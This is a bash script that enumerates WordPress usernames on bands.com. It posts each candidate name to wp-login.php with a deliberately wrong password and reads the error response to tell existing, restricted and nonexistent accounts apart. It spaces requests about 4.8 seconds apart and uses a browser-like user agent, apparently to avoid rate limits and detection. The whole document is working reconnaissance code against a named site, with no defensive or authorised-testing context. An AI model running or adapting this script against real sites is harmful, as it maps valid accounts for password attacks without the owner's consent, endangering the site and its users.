#!/bin/bash
# 1 request per candidate key -> existence (bands.com), >=4.5s apart
UA="${ARTEX_UA:-Mozilla/5.0}"; JAR=cj.txt
curl -sS -A "$UA" -c "$JAR" -b "$JAR" -o /dev/null "https://bands.com/wp-login.php"
for k in "$@"; do
  cb=$(date +%s%N)
  out=$(curl -sS -A "$UA" -b "$JAR" -c "$JAR" --max-time 40 \
        -X POST "https://bands.com/wp-login.php?cb=$cb" \
        --data-urlencode "log=$k" --data-urlencode "pwd=Zq9!wrong-oracle" \
        --data "testcookie=1" --data "rememberme=forever" -w '\n%{size_download}')
  size=$(echo "$out" | tail -1)
  if echo "$out" | grep -q "Logins are restricted"; then v=RESTRICTED
  elif echo "$out" | grep -q 'getElementById( "user_pass" )'; then v=EXISTS
  else v=NOEXIST; fi
  echo "$k size=$size $v"
  sleep 4.8
done
